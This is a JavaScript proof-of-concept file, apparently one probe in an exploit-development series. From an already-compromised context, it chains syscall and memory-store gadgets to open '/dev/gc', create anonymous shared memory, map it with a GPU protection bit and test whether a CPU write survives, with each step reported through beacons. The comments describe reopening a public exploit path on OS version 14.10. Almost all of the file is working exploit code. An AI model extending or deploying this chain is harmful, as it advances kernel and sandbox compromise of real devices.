// p916 -- does a MAP_SHARED shm page mapped with the GPU bit survive a CPU write? (bench hex0x42424242, 2026-12-16)
//
// WHY: p915 (SESSION_2026-12-14.md section 2n) measured that the first CPU write to a MAP_PRIVATE
// shm page mapped PROT_READ|PROT_GPU_READ kills the process, 31/31: the pivot is fired and never
// returns. That closes the mja00 gist's own mapping on 14.10. Three variants were never
// measured and could reopen the path; this probe is the first of them.
//
//   (a) MAP_SHARED on the same shm fd, same prot 0x11. A different vm_map_entry kind: no COW
//       copy object, no NEEDS_COPY. The gist needs MAP_PRIVATE for its COW step, but a SHARED
//       page that survives the touch is still a live GPU-mapped page, and that is the thing
//       14.10 does not otherwise have.
//
// ONE touch, nothing else. Every earlier gate is re-measured in the same process so the
// capture is self-contained; the probe ends on the readback.
//
//   r0  mmap a scratch page (477, anon)
//   r1  paint "/dev/gc"                                        (the open is kept: the capture
//                                                                records the fd even though this
//   r2  readback; open("/dev/gc", O_RDWR)                       probe never calls ioctl)
//   r3  shm_open(SHM_ANON, O_RDWR)                             -> shmfd
//   r4  ftruncate(shmfd, 0x4000)
//   r5  mmap(0, 0x4000, 0x11, MAP_SHARED=1, shmfd, 0)          -> S   (beacon flushed first)
//   r6  mlock(S, 0x4000)
//   r7  THE TOUCH: store_rax 0x4343434343434343 -> S+0x1000; then getpid
//                                                                (beacon flushed first: p915 showed
//                                                                 this is the lethal step on the
//                                                                 MAP_PRIVATE page, 31/31)
//   r8  read S+0x1000 back with read_memory.
//       0x4343...  -> the page is real, CPU-writable memory
//       0xFF.. / 0 -> not memory (the /dev/gc MMIO shape, STATE.md:5638)
//   r9  summary
//
// READING:
//   readback = the sentinel      SHM_SHARED_GPU_PAGE_WRITABLE: a live GPU-mapped page exists on 14.10
//   readback = 0xFF.. or 0       SHM_SHARED_GPU_PAGE_NOT_MEMORY
//   process ends at the store    the SHARED page is lethal too; variant (a) closed
//   any earlier gate -1          the named refusal; no touch is made
// errno is read only after a -1. Re-assignable globals.
function sh_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 10;

  if (!globalThis.SH) {
    globalThis.SH = {
      MMAP: 477, OPEN: 5, MLOCK: 203, FTRUNCATE: 480, SHM_OPEN: 482,
      PROT_R: 1, PROT_GPU_R: 0x10, MAP_SHARED: 1, MAP_ANON: 0x1000, O_RDWR: 2,
      page: 0, S: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      e_S: 'na', lock: 'na', e_lock: 'na', got: null,
    };
    const K = globalThis.SH;
    K.PATH = '/dev/gc';
    K.PAT = 0x4343434343434343n;
  }
  const K = globalThis.SH;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_SH');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr) => {
    try {
      const b = read_memory(Number(addr), 8, 'SH_Q');
      let q = 0n;
      for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
      return q;
    } catch (e) { return null; }
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('SH_SUM', 'gcfd=' + K.gcfd + '|errno_open=' + code(K.gcfd, K.e_gc) +
      '|shmfd=' + K.shmfd + '|errno_shm=' + code(K.shmfd, K.e_shm) +
      '|ftruncate=' + K.ftr + '|errno_ftr=' + code(K.ftr, K.e_ftr) +
      '|S=' + hx(K.S) + '|errno_S=' + code(K.S, K.e_S) +
      '|mlock=' + K.lock + '|errno_mlock=' + code(K.lock, K.e_lock) +
      '|readback=' + (K.got === null ? 'not_reached' : '0x' + K.got.toString(16)) +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('SH_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('SH_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const q = readQ(K.page);
      K.pathOk = (q === 0x0063672f7665642fn);
      beacon('SH_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('SH_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('SH_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('SH_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('SH_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('SH_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('SH_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        beacon('SH_CALL', 'op=mmap_shared|fd=' + K.shmfd + '|prot=0x11|MAP_SHARED|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_SHARED, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.S = s64(P[1]); K.e_S = errnoAt(P[2]);
      beacon('SH_R4', 'S=' + hx(K.S) + '|errno=' + code(K.S, K.e_S) + '|done=1');
      flush_beacons();
      if (K.S === -1) { finish('SHM_SHARED_GPU_BIT_REFUSED'); plan = getpid(); }
      else { plan = [sc(K.MLOCK, [K.S, 0x4000]), call(T.errno_fn, [])]; }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.lock = s64(P[1]); K.e_lock = errnoAt(P[2]);
      beacon('SH_R5', 'mlock=' + K.lock + '|errno=' + code(K.lock, K.e_lock) + '|done=1');
      flush_beacons();
      if (K.lock === -1) { finish('MLOCK_REFUSED'); plan = getpid(); }
      else {
        // THE TOUCH. Beacon first: on the MAP_PRIVATE page this step ended the process 31/31.
        beacon('SH_CALL', 'op=touch|addr=' + hx(K.S + 0x1000) + '|val=0x4343434343434343|warn=first_touch_of_gpu_page_MAP_SHARED');
        flush_beacons();
        plan = [store(K.PAT, K.S + 0x1000), getpid()[0]];
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.got = readQ(K.S + 0x1000);
      const real = (K.got === K.PAT);
      beacon('SH_R6', 'readback=' + (K.got === null ? 'read_failed' : '0x' + K.got.toString(16)) + '|real=' + (real ? 1 : 0) + '|done=1');
      flush_beacons();
      finish(real ? 'SHM_SHARED_GPU_PAGE_WRITABLE' : 'SHM_SHARED_GPU_PAGE_NOT_MEMORY');
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function sh_done() {
  return (globalThis.POC_ROUND || 0) >= 8 || (globalThis.SH && globalThis.SH.done === true);
}

var poc_run = sh_run;
var poc_done = sh_done;
